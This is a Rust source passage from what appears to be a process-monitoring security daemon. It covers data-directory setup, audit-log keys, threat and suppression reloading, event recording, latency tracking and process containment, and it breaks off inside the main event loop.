//! Daemon startup, data-directory layout and the event loop.
//!
//! This crate wires configuration, analysis, policy and logging. Windows ETW
//! is connected by the binary; the Linux interceptor is not wired yet.
//!
//! Privilege separation, the watchdog and signal handling are intentionally
//! absent from this milestone.

use chrono::Utc;
use grabe_analyzer::{
    Analyzer, AnalyzerContext, AnalyzerError,
    threats::{FileDigest, LoadReport, ReloadEvent, ThreatError, ThreatSet, ThreatWatcher},
};
use grabe_config::{Config, ConfigError};
use grabe_contain::Containment;
use grabe_events::RawEvent;
use grabe_events::{AlertLevel, Decision, EventKind};
use grabe_logger::{
    LogEntryBody, LogError, LogRecord, Logger, LoggerOptions, OpenReport, ThreatListFile,
    generate_key, load_key,
};
use grabe_policy::{
    Policy, PolicyOptions, SuppressionError, SuppressionReloadEvent, SuppressionSet,
    SuppressionWatcher,
};
use grabe_watcher::WatcherEvent;
use sha2::Digest;
use std::{
    collections::{HashMap, VecDeque},
    fs,
    future::Future,
    io::{self, BufWriter, Write},
    path::{Path, PathBuf},
    sync::Arc,
    time::{Duration, SystemTime},
};
use thiserror::Error;
use tokio::sync::{broadcast, mpsc, watch};
use tokio::time::Instant;

/// File name of the audit-log HMAC key inside the data directory.
pub const KEY_FILE: &str = "audit.key";
/// Sub-directory holding the audit log segments.
pub const LOG_DIR: &str = "logs";
/// File name of the hot-reloaded suppression list inside the data directory.
pub const SUPPRESSIONS_FILE: &str = "suppressions.toml";

/// Platform default data directory.
///
/// On Windows this is `%LOCALAPPDATA%\grabe`; on Unix it is `/var/lib/grabe`.
#[cfg(windows)]
pub fn default_data_dir() -> PathBuf {
    std::env::var_os("LOCALAPPDATA")
        .map(PathBuf::from)
        .map(|base| base.join("grabe"))
        .unwrap_or_else(|| PathBuf::from(r"C:\ProgramData\grabe"))
}

#[cfg(unix)]
pub fn default_data_dir() -> PathBuf {
    PathBuf::from("/var/lib/grabe")
}

#[cfg(not(any(windows, unix)))]
pub fn default_data_dir() -> PathBuf {
    PathBuf::from("grabe-data")
}

/// Paths derived from one data directory.
#[derive(Debug, Clone)]
pub struct DataPaths {
    data_dir: PathBuf,
}

impl DataPaths {
    pub fn new(data_dir: impl Into<PathBuf>) -> Self {
        Self {
            data_dir: data_dir.into(),
        }
    }

    pub fn data_dir(&self) -> &Path {
        &self.data_dir
    }

    pub fn key_path(&self) -> PathBuf {
        self.data_dir.join(KEY_FILE)
    }

    pub fn log_dir(&self) -> PathBuf {
        self.data_dir.join(LOG_DIR)
    }

    pub fn suppressions_path(&self) -> PathBuf {
        self.data_dir.join(SUPPRESSIONS_FILE)
    }
}

/// What [`init`] created.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct InitReport {
    pub data_dir: PathBuf,
    pub key_path: PathBuf,
}

/// Errors from [`init`].
#[derive(Debug, Error)]
pub enum InitError {
    #[error("failed to create data directory {path}: {source}")]
    CreateDir {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("failed to create event recording {path}: {source}")]
    Recording {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("refusing to overwrite existing log key {path}")]
    KeyExists { path: PathBuf },
    #[error("failed to create log key {path}: {source}")]
    Key {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
}

/// Create the data directory and a fresh audit-log HMAC key.
///
/// The key is created exclusively, so an existing key is never overwritten.
///
/// On Windows the key file is protected only by the directory ACL: the current
/// user (and anything that can read the data directory) can read it. The
/// `TODO(windows-acl)` in `grabe-logger` tracks closing that gap.
pub fn init(data_dir: &Path) -> Result<InitReport, InitError> {
    fs::create_dir_all(data_dir).map_err(|source| InitError::CreateDir {
        path: data_dir.to_path_buf(),
        source,
    })?;

    let key_path = data_dir.join(KEY_FILE);
    match generate_key(&key_path) {
        Ok(()) => Ok(InitReport {
            data_dir: data_dir.to_path_buf(),
            key_path,
        }),
        Err(source) if source.kind() == io::ErrorKind::AlreadyExists => {
            Err(InitError::KeyExists { path: key_path })
        }
        Err(source) => Err(InitError::Key {
            path: key_path,
            source,
        }),
    }
}

/// Paths and options needed by [`start`].
#[derive(Debug, Clone)]
pub struct RunOptions {
    pub config: PathBuf,
    pub threats: PathBuf,
    pub data_dir: PathBuf,
    pub debug_all: bool,
    pub bundle_dir: Option<PathBuf>,
    pub record_events: Option<PathBuf>,
    pub contain_mode: Option<grabe_contain::Mode>,
}

/// In-memory ETW timing carried beside a raw event. Never serialized.
#[derive(Debug, Clone, Copy, Default, PartialEq)]
pub struct EventTiming {
    pub event_time_ns: u64,
    pub callback_time_ns: u64,
    pub handoff_time_ns: u64,
}

#[derive(Debug, Clone, PartialEq)]
pub struct SourcedEvent {
    pub raw: RawEvent,
    pub timing: EventTiming,
}
impl From<RawEvent> for SourcedEvent {
    fn from(raw: RawEvent) -> Self {
        Self {
            raw,
            timing: EventTiming::default(),
        }
    }
}
impl PartialEq<RawEvent> for SourcedEvent {
    fn eq(&self, other: &RawEvent) -> bool {
        self.raw == *other
    }
}

const LATENCY_BUCKETS: usize = 64;
#[derive(Clone)]
struct LatencyHistogram {
    buckets: [u64; LATENCY_BUCKETS],
    count: u64,
    max: u64,
}
impl Default for LatencyHistogram {
    fn default() -> Self {
        Self {
            buckets: [0; LATENCY_BUCKETS],
            count: 0,
            max: 0,
        }
    }
}
impl LatencyHistogram {
    fn record(&mut self, value_ms: u64) {
        let bucket = if value_ms == 0 {
            0
        } else {
            (64 - value_ms.leading_zeros() as usize).min(LATENCY_BUCKETS - 1)
        };
        self.buckets[bucket] = self.buckets[bucket].saturating_add(1);
        self.count = self.count.saturating_add(1);
        self.max = self.max.max(value_ms);
    }
    fn percentile(&self, numerator: u64, denominator: u64) -> u64 {
        if self.count == 0 {
            return 0;
        }
        let rank = self
            .count
            .saturating_mul(numerator)
            .div_ceil(denominator)
            .max(1);
        let mut seen = 0u64;
        for (index, count) in self.buckets.iter().enumerate() {
            seen = seen.saturating_add(*count);
            if seen >= rank {
                return if index == 0 { 0 } else { 1u64 << (index - 1) };
            }
        }
        self.max
    }
}

#[derive(Default)]
struct LatencySummary {
    etw_delivery: LatencyHistogram,
    pipeline: LatencyHistogram,
    action: LatencyHistogram,
}
impl LatencySummary {
    fn log(&self, window: &str) {
        for (stage, hist) in [
            ("etw_delivery_ms", &self.etw_delivery),
            ("pipeline_ms", &self.pipeline),
            ("action_ms", &self.action),
        ] {
            tracing::info!(
                window,
                stage,
                count = hist.count,
                median = hist.percentile(50, 100),
                p95 = hist.percentile(95, 100),
                maximum = hist.max,
                "latency summary"
            );
        }
    }
}

fn elapsed_ms(start: Instant, end: Instant) -> u64 {
    end.checked_duration_since(start)
        .unwrap_or_default()
        .as_millis()
        .min(u128::from(u64::MAX)) as u64
}

const ACTION_START_CAP: usize = 4096;
#[derive(Default)]
struct ActionStarts {
    rows: HashMap<u64, (Instant, Instant)>,
    order: VecDeque<u64>,
}
impl ActionStarts {
    fn insert(&mut self, id: u64, analyzer_done: Instant, policy_done: Instant) {
        self.rows.remove(&id);
        self.order.retain(|old| *old != id);
        self.rows.insert(id, (analyzer_done, policy_done));
        self.order.push_back(id);
        while self.rows.len() > ACTION_START_CAP {
            if let Some(old) = self.order.pop_front() {
                self.rows.remove(&old);
            }
        }
    }
    fn remove(&mut self, id: u64) -> Option<(Instant, Instant)> {
        self.order.retain(|old| *old != id);
        self.rows.remove(&id)
    }
}

const DESCENDANT_CAP: usize = 4096;
const DESCENDANT_WINDOW_NS: u64 = 60_000_000_000;
const CONTAINED_TTL: Duration = Duration::from_secs(120);
const CONTAINED_CAP: usize = 4096;
const PROCESS_IDENTITY_CAP: usize = 8192;
#[derive(Default)]
struct BoundedDescendants {
    rows: HashMap<u32, (u32, u64)>,
    order: VecDeque<u32>,
}
impl BoundedDescendants {
    fn observe(&mut self, pid: u32, ppid: u32, timestamp_ns: u64) {
        self.rows
            .retain(|_, (_, ts)| timestamp_ns.saturating_sub(*ts) <= DESCENDANT_WINDOW_NS);
        self.order.retain(|old_pid| self.rows.contains_key(old_pid));
        self.rows.remove(&pid);
        self.order.retain(|existing| *existing != pid);
        self.order.push_back(pid);
        self.rows.insert(pid, (ppid, timestamp_ns));
        while self.rows.len() > DESCENDANT_CAP {
            if let Some(old) = self.order.pop_front() {
                self.rows.remove(&old);
            } else {
                break;
            }
        }
    }
    fn descendants(&self, root: u32) -> Vec<grabe_contain::Target> {
        let mut found = vec![root];
        let mut out = Vec::new();
        let mut i = 0;
        while i < found.len() {
            let parent = found[i];
            i += 1;
            for (&pid, &(ppid, ts)) in &self.rows {
                if ppid == parent && !found.contains(&pid) {
                    found.push(pid);
                    out.push(grabe_contain::Target {
                        pid,
                        expected_start_unix_ns: ts,
                    });
                }
            }
        }
        out
    }
}

#[derive(Default)]
struct ContainedSet {
    rows: VecDeque<(u32, u64, Instant)>,
}

impl ContainedSet {
    fn prune(&mut self, now: Instant) {
        self.rows.retain(|(_, _, inserted)| {
            now.checked_duration_since(*inserted)
                .is_some_and(|age| age < CONTAINED_TTL)
        });
    }

    fn contains(&mut self, pid: u32, start_ns: u64, now: Instant) -> bool {
        self.prune(now);
        self.rows
            .iter()
            .any(|(stored_pid, stored_start, _)| *stored_pid == pid && *stored_start == start_ns)
    }

    fn insert(&mut self, pid: u32, start_ns: u64, now: Instant) {
        self.prune(now);
        self.rows.retain(|(stored_pid, _, _)| *stored_pid != pid);
        self.rows.push_back((pid, start_ns, now));
        while self.rows.len() > CONTAINED_CAP {
            self.rows.pop_front();
        }
    }
}

#[derive(Default)]
struct ProcessIdentities {
    rows: HashMap<u32, (u64, Instant)>,
    order: VecDeque<u32>,
}

impl ProcessIdentities {
    fn observe(&mut self, pid: u32, start_ns: u64, now: Instant) {
        self.rows.retain(|_, (_, inserted)| {
            now.checked_duration_since(*inserted)
                .is_some_and(|age| age < CONTAINED_TTL)
        });
        self.order.retain(|old_pid| self.rows.contains_key(old_pid));
        self.rows.remove(&pid);
        self.order.retain(|existing| *existing != pid);
        self.rows.insert(pid, (start_ns, now));
        self.order.push_back(pid);
        while self.rows.len() > PROCESS_IDENTITY_CAP {
            if let Some(old) = self.order.pop_front() {
                self.rows.remove(&old);
            }
        }
    }

    fn start_time(&self, pid: u32, now: Instant) -> Option<u64> {
        self.rows.get(&pid).and_then(|(start_ns, inserted)| {
            now.checked_duration_since(*inserted)
                .filter(|age| *age < CONTAINED_TTL)
                .map(|_| *start_ns)
        })
    }
}

struct ContainmentLog {
    record: LogRecord,
    contained: Option<grabe_contain::Target>,
}

#[derive(Clone, Copy)]
struct ProcessArrival {
    pid: u32,
    ppid: u32,
    start_ns: u64,
    parent_start_ns: Option<u64>,
}

fn contain_on_arrival(
    contained: &mut ContainedSet,
    backend: &dyn Containment,
    mode: grabe_contain::Mode,
    arrival: ProcessArrival,
    now: Instant,
) -> Option<(
    grabe_contain::Target,
    grabe_logger::ContainmentReason,
    grabe_contain::Outcome,
)> {
    let parent_start_ns = arrival.parent_start_ns?;
    if !contained.contains(arrival.ppid, parent_start_ns, now) {
        return None;
    }
    let target = grabe_contain::Target {
        pid: arrival.pid,
        expected_start_unix_ns: arrival.start_ns,
    };
    let outcome = backend.contain(target, mode);
    if matches!(
        outcome,
        grabe_contain::Outcome::Contained { .. } | grabe_contain::Outcome::DryRun
    ) {
        contained.insert(target.pid, target.expected_start_unix_ns, now);
    }
    Some((
        target,
        grabe_logger::ContainmentReason::DescendantOfContained,
        outcome,
    ))
}

/// Errors raised during startup and while handling an event.
#[derive(Debug, Error)]
pub enum DaemonError {
    #[cfg(windows)]
    #[error("failed to start Windows ETW monitor: {0}")]
    Monitor(#[from] grabe_interceptor_win::MonitorError),
    #[cfg(windows)]
    #[error(
        "failed to start Windows ETW monitor (PID {pid:?}, time {time}): Win32 error {code}: {message}{hint}"
    )]
    MonitorStart {
        pid: Option<u32>,
        time: String,
        code: u32,
        message: String,
        hint: String,
        #[source]
        source: grabe_interceptor_win::MonitorError,
    },
    #[error("failed to load configuration {path}: {source}")]
    Config {
        path: PathBuf,
        #[source]
        source: Box<ConfigError>,
    },
    #[error("failed to create data directory {path}: {source}")]
    DataDir {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("failed to create event recording {path}: {source}")]
    Recording {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("failed to load audit key {path}: {source}; run `grabe-daemon init` first")]
    Key {
        path: PathBuf,
        #[source]
        source: io::Error,
    },
    #[error("failed to load threat list from {path}: {source}")]
    Threats {
        path: PathBuf,
        #[source]
        source: ThreatError,
    },
    #[error("failed to load suppressions from {path}: {source}")]
    Suppressions {
        path: PathBuf,
        #[source]
        source: SuppressionError,
    },
    #[error(transparent)]
    Logger(#[from] LogError),
    #[error(transparent)]
    Analyzer(#[from] AnalyzerError),
}

/// A started daemon: every subsystem is loaded and the initial log records are
/// written. Call [`Daemon::run_loop`] to process events.
pub struct Daemon {
    analyzer: Analyzer,
    logger: Logger,
    policy: Policy,
    threat_watcher: ThreatWatcher,
    suppression_watcher: SuppressionWatcher,
    threat_updates: watch::Receiver<Arc<ThreatSet>>,
    threat_events: broadcast::Receiver<ReloadEvent>,
    suppression_updates: watch::Receiver<Arc<SuppressionSet>>,
    suppression_events: broadcast::Receiver<SuppressionReloadEvent>,
    open_report: OpenReport,
    initial_threats: LoadReport,
    log_dir: PathBuf,
    data_dir: PathBuf,
    log_key: grabe_logger::Key,
    logger_options: LoggerOptions,
    alerts: broadcast::Sender<DaemonAlert>,
    drop_burst_per_min: u64,
    heartbeat_timeout_secs: u64,
    memory_ring_events: usize,
    debug_all: bool,
    configured_bundle_dir: Option<PathBuf>,
    recorder: Option<EventRecorder>,
    recording_meta: Option<RecordingMeta>,
    recording_meta_path: Option<PathBuf>,
    contain_mode: Option<grabe_contain::Mode>,
    containment: Arc<grabe_contain::NativeContainment>,
}

#[derive(serde::Serialize)]
struct RecordingMeta {
    version: &'static str,
    config_sha256: String,
    threats: Vec<ThreatHash>,
    start_time: String,
    end_time: Option<String>,
    event_count: u64,
    debug_mode: bool,
    configured_bundle_dir: Option<PathBuf>,
    watcher_bundle_dir: Option<PathBuf>,
    tor_browser_version: Option<String>,
}

#[derive(serde::Serialize)]
struct ThreatHash {
    name: String,
    sha256: String,
}

fn write_meta(path: &Path, meta: &RecordingMeta) -> io::Result<()> {
    let mut bytes = serde_json::to_vec_pretty(meta).map_err(io::Error::other)?;
    bytes.push(b'\n');
    fs::write(path, bytes)
}

fn meta_path(record_path: &Path) -> PathBuf {
    let mut name = record_path.as_os_str().to_owned();
    name.push(".meta.json");
    PathBuf::from(name)
}

struct EventRecorder {
    writer: Box<dyn Write + Send>,
    events: u64,
    errors: u64,
    enabled: bool,
}

impl EventRecorder {
    fn create(path: &Path) -> io::Result<Self> {
        let mut options = fs::OpenOptions::new();
        options.write(true).create_new(true);
        #[cfg(unix)]
        {
            use std::os::unix::fs::OpenOptionsExt;
            options.mode(0o600);
        }
        #[cfg(windows)]
        // TODO(windows-acl): restrict access to the recording file.
        let _ = ();
        let file = options.open(path)?;
        Ok(Self::from_writer(BufWriter::new(file)))
    }

    fn from_writer(writer: impl Write + Send + 'static) -> Self {
        Self {
            writer: Box::new(writer),
            events: 0,
            errors: 0,
            enabled: true,
        }
    }

    /// Record replayable events only; HookHeartbeat is emitted every second and has no replay value.
    fn record(&mut self, event: &RawEvent) {
        if !self.enabled
            || !matches!(
                event.event_kind,
                EventKind::ProcessSpawn | EventKind::EventLoss { .. }
            )
        {
            return;
        }
        let result = serde_json::to_writer(&mut self.writer, event)
            .and_then(|()| self.writer.write_all(b"\n").map_err(serde_json::Error::io));
        if let Err(error) = result {
            self.errors = self.errors.saturating_add(1);
            self.enabled = false;
            tracing::warn!(%error, "event recording disabled after a write failure");
        } else {
            self.events = self.events.saturating_add(1);
        }
    }

    fn flush(&mut self) {
        if self.enabled
            && let Err(error) = self.writer.flush()
        {
            self.errors = self.errors.saturating_add(1);
            self.enabled = false;
            tracing::warn!(%error, "event recording disabled after a flush failure");
        }
    }
}

#[derive(Debug, Clone, PartialEq)]
pub enum DaemonAlert {
    Event(Box<LogEntryBody>),
    EventLoss { count: u64 },
    DropBurst { count: u64, level: AlertLevel },
    HeartbeatLost { level: AlertLevel },
    LoggerFailure { message: String },
}

fn broadcast_alert(alerts: &broadcast::Sender<DaemonAlert>, alert: DaemonAlert) {
    let summary = match &alert {
        DaemonAlert::Event(body) => {
            format!(
                "high alert decision for process pid {}",
                body.event.event.pid
            )
        }
        DaemonAlert::EventLoss { count } => format!("ETW reported {count} lost events"),
        DaemonAlert::DropBurst { count, .. } => {
            format!("event drop burst: {count} events lost in one minute")
        }
        DaemonAlert::HeartbeatLost { .. } => "event source heartbeat lost".to_owned(),
        DaemonAlert::LoggerFailure { .. } => "audit logger failure; events are buffered".to_owned(),
    };
    tracing::warn!(alert = %summary, "daemon alert");
    let _ = alerts.send(alert);
}

/// Append/reopen boundary for the daemon audit log.
pub trait LogSink {
    fn append(&mut self, record: LogRecord) -> Result<u64, LogError>;
    fn reopen(&mut self) -> Result<(), LogError>;
    fn flush(&mut self) -> Result<(), LogError> {
        Ok(())
    }
}

struct LoggerSink {
    logger: Logger,
    log_dir: PathBuf,
    key: grabe_logger::Key,
    options: LoggerOptions,
}

impl LogSink for LoggerSink {
    fn append(&mut self, record: LogRecord) -> Result<u64, LogError> {
        self.logger.append(record)
    }

    fn reopen(&mut self) -> Result<(), LogError> {
        let (logger, _) = Logger::open_dir(&self.log_dir, self.key.clone(), self.options)?;
        self.logger = logger;
        Ok(())
    }

    fn flush(&mut self) -> Result<(), LogError> {
        self.logger.flush()
    }
}

impl Daemon {
    /// The audit log opened by this run.
    pub fn open_report(&self) -> &OpenReport {
        &self.open_report
    }

    /// The initial threat-list load report (the same digests written to the log).
    pub fn initial_threat_report(&self) -> &LoadReport {
        &self.initial_threats
    }

    /// Subscribe to alerts raised by the event loop.
    pub fn subscribe_alerts(&self) -> broadcast::Receiver<DaemonAlert> {
        self.alerts.subscribe()
    }
}

/// Load configuration, threats, suppressions and the audit log, then write the
/// startup records.
///
/// Order matters: the data directory must already contain the key created by
/// [`init`], the threat list must validate before anything is logged, and the
/// log directory is created by [`Logger::open_dir`].
pub fn start(options: &RunOptions) -> Result<Daemon, DaemonError> {
    let config = Arc::new(
        Config::load(&options.config).map_err(|source| DaemonError::Config {
            path: options.config.clone(),
            source: Box::new(source),
        })?,
    );

    let paths = DataPaths::new(options.data_dir.clone());
    fs::create_dir_all(paths.data_dir()).map_err(|source| DaemonError::DataDir {
        path: paths.data_dir().to_path_buf(),
        source,
    })?;

    let key_path = paths.key_path();
    let key = load_key(&key_path).map_err(|source| DaemonError::Key {
        path: key_path,
        source,
    })?;

    let (threat_watcher, initial_threats) =
        ThreatWatcher::start(&options.threats).map_err(|source| DaemonError::Threats {
            path: options.threats.clone(),
            source,
        })?;

    let suppressions_path = paths.suppressions_path();
    let (suppression_watcher, suppression_report) = SuppressionWatcher::start(&suppressions_path)
        .map_err(|source| {
        DaemonError::Suppressions {
            path: suppressions_path,
            source,
        }
    })?;
    tracing::info!(
        loaded = suppression_report.loaded,
        expired_pruned = suppression_report.expired_pruned,
        "suppressions loaded"
    );

    let logger_options = LoggerOptions::from_config(
        config.logger.rotate_mb,
        config.logger.rotate_hours,
        config.logger.retention_days,
    );
    let log_dir = paths.log_dir();
    let (mut logger, open_report) = Logger::open_dir(&log_dir, key.clone(), logger_options)?;

    // `open_dir` writes its own DaemonRestarted when it had to start a new
    // segment after a problem. Otherwise a non-zero next sequence means this log
    // already contains records from an earlier run.
    if open_report.next_seq > 1 && !open_report.restarted {
        logger.append(LogRecord::DaemonRestarted {
            timestamp: Utc::now(),
            gap_secs: previous_run_gap(&open_report.file),
        })?;
    }

    logger.append(threat_list_loaded(&initial_threats))?;

    let analyzer = Analyzer::new(
        Arc::clone(&config),
        AnalyzerContext::default(),
        threat_watcher.current(),
    );
    if let Some(bundle_dir) = &options.bundle_dir {
        analyzer.set_context(AnalyzerContext {
            bundle_dir: Some(bundle_dir.clone()),
        });
    }
    let policy_options = PolicyOptions {
        block_mode: options.contain_mode.is_some(),
        ..PolicyOptions::default()
    };
    let policy = Policy::new(Arc::clone(&config), policy_options)
        .with_suppressions(suppression_watcher.current());

    let threat_updates = threat_watcher.subscribe();
    let threat_events = threat_watcher.subscribe_events();
    let suppression_updates = suppression_watcher.subscribe();
    let suppression_events = suppression_watcher.subscribe_events();

    let (alerts, _) = broadcast::channel(256);
    let recorder = options
        .record_events
        .as_deref()
        .map(|path| {
            EventRecorder::create(path).map_err(|source| DaemonError::Recording {
                path: path.to_path_buf(),
                source,
            })
        })
        .transpose()?;
    let recording_meta = if let Some(record_path) = &options.record_events {
        let config_bytes = fs::read(&options.config).map_err(|source| DaemonError::Recording {
            path: options.config.clone(),
            source,
        })?;
        let meta = RecordingMeta {
            version: env!("CARGO_PKG_VERSION"),
            config_sha256: hex::encode(sha2::Sha256::digest(config_bytes)),
            threats: initial_threats
                .files
                .iter()
                .map(|file| ThreatHash {
                    name: file.name.clone(),
                    sha256: file.sha256.clone(),
                })
                .collect(),
            start_time: Utc::now().to_rfc3339(),
            end_time: None,
            event_count: 0,
            debug_mode: options.debug_all,
            configured_bundle_dir: options.bundle_dir.clone(),
            watcher_bundle_dir: None,
            tor_browser_version: None,
        };
        write_meta(&meta_path(record_path), &meta).map_err(|source| DaemonError::Recording {
            path: meta_path(record_path),
            source,
        })?;
        Some(meta)
    } else {
        None
    };

    let containment = Arc::new(grabe_contain::NativeContainment::new(
        grabe_contain::GuardRails::for_current_process(options.bundle_dir.iter().cloned()),
    ));
    Ok(Daemon {
        analyzer,
        logger,
        policy,
        threat_watcher,
        suppression_watcher,
        threat_updates,
        threat_events,
        suppression_updates,
        suppression_events,
        open_report,
        initial_threats,
        log_dir,
        data_dir: paths.data_dir().to_path_buf(),
        log_key: key,
        logger_options,
        alerts,
        drop_burst_per_min: config.daemon.drop_burst_per_min,
        heartbeat_timeout_secs: config.daemon.heartbeat_timeout_secs,
        memory_ring_events: config.daemon.memory_ring_events,
        debug_all: options.debug_all,
        configured_bundle_dir: options.bundle_dir.clone(),
        recorder,
        recording_meta,
        recording_meta_path: options.record_events.as_deref().map(meta_path),
        contain_mode: options.contain_mode,
        containment,
    })
}

/// Process watcher, threat/suppression reloads and raw events until `source`
/// ends.
///
/// `ProcessAttached` installs the Tor Browser bundle directory on the analyzer;
/// `ProcessExited` leaves it unchanged. A raw event is classified, decided and appended to
/// the audit log.
pub async fn run_loop<S: EventSource>(
    daemon: Daemon,
    source: S,
    watcher_events: mpsc::Receiver<WatcherEvent>,
) -> Result<(), DaemonError> {
    run_loop_inner(
        daemon,
        source,
        watcher_events,
        None,
        std::future::pending(),
        false,
    )
    .await
}

/// Run the event loop with an injected shutdown signal. On shutdown, stop the
/// source, drain events it already queued, and flush the audit log.
pub async fn run_loop_with_shutdown<S: EventSource, F: Future<Output = ()> + Send>(
    daemon: Daemon,
    source: S,
    watcher_events: mpsc::Receiver<WatcherEvent>,
    shutdown: F,
) -> Result<(), DaemonError> {
    run_loop_inner(daemon, source, watcher_events, None, shutdown, true).await
}

/// Run the event loop with an injected audit-log sink.
///
/// This is primarily useful for exercising write and recovery failures without
/// relying on filesystem timing or disk state.
pub async fn run_loop_with_sink<S: EventSource, L: LogSink + 'static>(
    daemon: Daemon,
    source: S,
    watcher_events: mpsc::Receiver<WatcherEvent>,
    sink: L,
) -> Result<(), DaemonError> {
    run_loop_inner(
        daemon,
        source,
        watcher_events,
        Some(Box::new(sink)),
        std::future::pending(),
        false,
    )
    .await
}

async fn run_loop_inner<S: EventSource, F: Future<Output = ()> + Send>(
    daemon: Daemon,
    mut source: S,
    mut watcher_events: mpsc::Receiver<WatcherEvent>,
    injected_sink: Option<Box<dyn LogSink>>,
    shutdown: F,
    shutdown_enabled: bool,
) -> Result<(), DaemonError> {
    let Daemon {
        mut analyzer,
        logger,
        mut policy,
        threat_watcher,
        suppression_watcher,
        mut threat_updates,
        mut threat_events,
        mut suppression_updates,
        mut suppression_events,
        log_dir,
        data_dir,
        log_key,
        logger_options,
        alerts,
        drop_burst_per_min,
        heartbeat_timeout_secs,
        memory_ring_events,
        debug_all,
        configured_bundle_dir,
        mut recorder,
        mut recording_meta,
        recording_meta_path,
        contain_mode,
        containment,
        ..
    } = daemon;

    let mut watcher_open = true;
    let mut threat_events_open = true;
    let mut threat_updates_open = true;
    let mut suppression_events_open = true;
    let mut suppression_updates_open = true;
    let mut pending = VecDeque::new();
    let ring_limit = memory_ring_events;
    let mut next_event_id = logger.next_event_id();
    let mut sink: Box<dyn LogSink> = injected_sink.unwrap_or_else(|| {
        Box::new(LoggerSink {
            logger,
            log_dir,
            key: log_key,
            options: logger_options,
        })
    });
    let mut recovery = LogRecovery {
        ring_limit,
        alerts: alerts.clone(),
        dropped: 0,
    };
    let heartbeat_timeout = Duration::from_secs(heartbeat_timeout_secs);
    let mut last_heartbeat = None;
    let mut heartbeat_outage = false;
    let mut log_outage = false;
    let mut drop_alerted = false;
    let mut loss_window = VecDeque::<(Instant, u64)>::new();
    let mut process_children = BoundedDescendants::default();
    let mut process_identities = ProcessIdentities::default();
    let (containment_tx, mut containment_rx) = mpsc::unbounded_channel::<ContainmentLog>();
    let mut contained_set = ContainedSet::default();
    let mut containment_counts = [0u64; 5];
    let mut descendants_contained = 0u64;
    let mut containment_latencies = Vec::<u64>::new();
    let mut latencies = LatencySummary::default();
    let mut action_starts = ActionStarts::default();
    let mut journal_skips = JournalSkipCounts::default();
    let heartbeat_tick = tokio::time::interval(Duration::from_millis(100));
    tokio::pin!(heartbeat_tick);
    tokio::pin!(shutdown);
    let mut shutdown_requested = false;
    let journal_path = data_dir.join("manual-actions.jsonl");
    let offset_path = data_dir.join("manual-actions.offset");
    let mut journal_tick = tokio::time::interval(Duration::from_secs(1));
    journal_tick.set_missed_tick_behavior(tokio::time::MissedTickBehavior::Skip);

    #[cfg(windows)]
    source.startup()?;
    if source.expects_heartbeat() {
        last_heartbeat = Some(Instant::now());
    }
    let stats_tick = tokio::time::interval(Duration::from_secs(60));
    tokio::pin!(stats_tick);
    let recording_tick = tokio::time::interval(Duration::from_secs(1));
    tokio::pin!(recording_tick);

    // Drain actions recorded while the daemon was stopped before processing
    // live events. The persisted byte offset makes the first interval tick a no-op.
    match ingest_manual_actions(&journal_path, &offset_path) {
        Ok(batch) => {
            journal_skips.add(batch.skips);
            for record in batch.records {
                append_resilient(
                    sink.as_mut(),
                    &mut pending,
                    record,
                    &mut recovery,
                    &mut log_outage,
                )
                .await;
            }
        }
        Err(error) => tracing::warn!(%error, "manual action journal ingest failed"),
    }

    loop {
        tokio::select! {
            biased;
            Some(item) = containment_rx.recv() => {
                let ContainmentLog { record, contained } = item;
                if let LogRecord::ContainmentAction { event_id, .. } = &record
                    && let Some((analyzer_done, policy_done)) = action_starts.remove(*event_id)
                {
                    let action_done = Instant::now();
                    latencies.action.record(elapsed_ms(policy_done, action_done));
                    tracing::trace!(event_id = *event_id, analyzer_ms = elapsed_ms(analyzer_done, policy_done), action_ms = elapsed_ms(policy_done, action_done), "event stage timestamps");
                }
                if let Some(target) = contained {
                    contained_set.insert(target.pid, target.expected_start_unix_ns, Instant::now());
                }
                if let LogRecord::ContainmentAction { outcome, latency_ms, reason, .. } = &record {
                    if *reason == Some(grabe_logger::ContainmentReason::DescendantOfContained)
                        && matches!(outcome, grabe_contain::Outcome::Contained { .. })
                    {
                        descendants_contained = descendants_contained.saturating_add(1);
                    }
                    match outcome {
                        grabe_contain::Outcome::Contained { .. } => containment_counts[0] += 1,
                        grabe_contain::Outcome::DryRun => containment_counts[1] += 1,
                        grabe_contain::Outcome::Refused(_) => containment_counts[2] += 1,
                        grabe_contain::Outcome::IdentityMismatch => containment_counts[3] += 1,
                        grabe_contain::Outcome::AlreadyExited => containment_counts[4] += 1,
                        _ => {}
                    }
                    containment_latencies.push(*latency_ms);
                    if containment_latencies.len() > 100_000 { containment_latencies.remove(0); }
                }
                append_resilient(sink.as_mut(), &mut pending, record, &mut recovery, &mut log_outage).await;
            }
            _ = &mut shutdown, if shutdown_enabled && !shutdown_requested => {
                shutdown_requested = true;
                source.stop()?;
            },
            _ = journal_tick.tick() => {
                match ingest_manual_actions(&journal_path, &offset_path) {
                    Ok(batch) => {
                      journal_skips.add(batch.skips);
                      for record in batch.records {
                        append_resilient(sink.as_mut(), &mut pending, record, &mut recovery, &mut log_outage).await;
                      }
                    },
                    Err(error) => tracing::warn!(%error, "manual action journal ingest failed"),
                }
            },
            event = watcher_events.recv(), if watcher_open && !shutdown_requested => match event {
                Some(WatcherEvent::ProcessAttached(attached)) => {
                    containment.add_bundle_dir(attached.bundle_dir.clone());
                    if let Some(meta) = &mut recording_meta {
                        meta.watcher_bundle_dir = Some(attached.bundle_dir.clone());
                        meta.tor_browser_version = attached.version.clone();
                    }
                    if let Some(flag_bundle_dir) = &configured_bundle_dir
                        && flag_bundle_dir != &attached.bundle_dir
                    {
                        tracing::warn!(
                            flag_bundle_dir = %flag_bundle_dir.display(),
                            watcher_bundle_dir = %attached.bundle_dir.display(),
                            "watcher bundle_dir differs from --bundle-dir; using watcher value for analyzer"
                        );
                    }
                    tracing::info!(
                        pid = attached.pid,
                        bundle = %attached.bundle_dir.display(),
                        "Tor Browser attached"
                    );
                    analyzer.set_context(AnalyzerContext {
                        bundle_dir: Some(attached.bundle_dir.clone()),
                    });
                    #[cfg(windows)]
                    source.process_attached(attached.pid, &attached.bundle_dir)?;
                }
                Some(WatcherEvent::ProcessExited { pid }) => {
                    tracing::info!(pid, "Tor Browser exited");
                    #[cfg(windows)]
                    source.process_exited(pid);
                }
                None => watcher_open = false,
            },
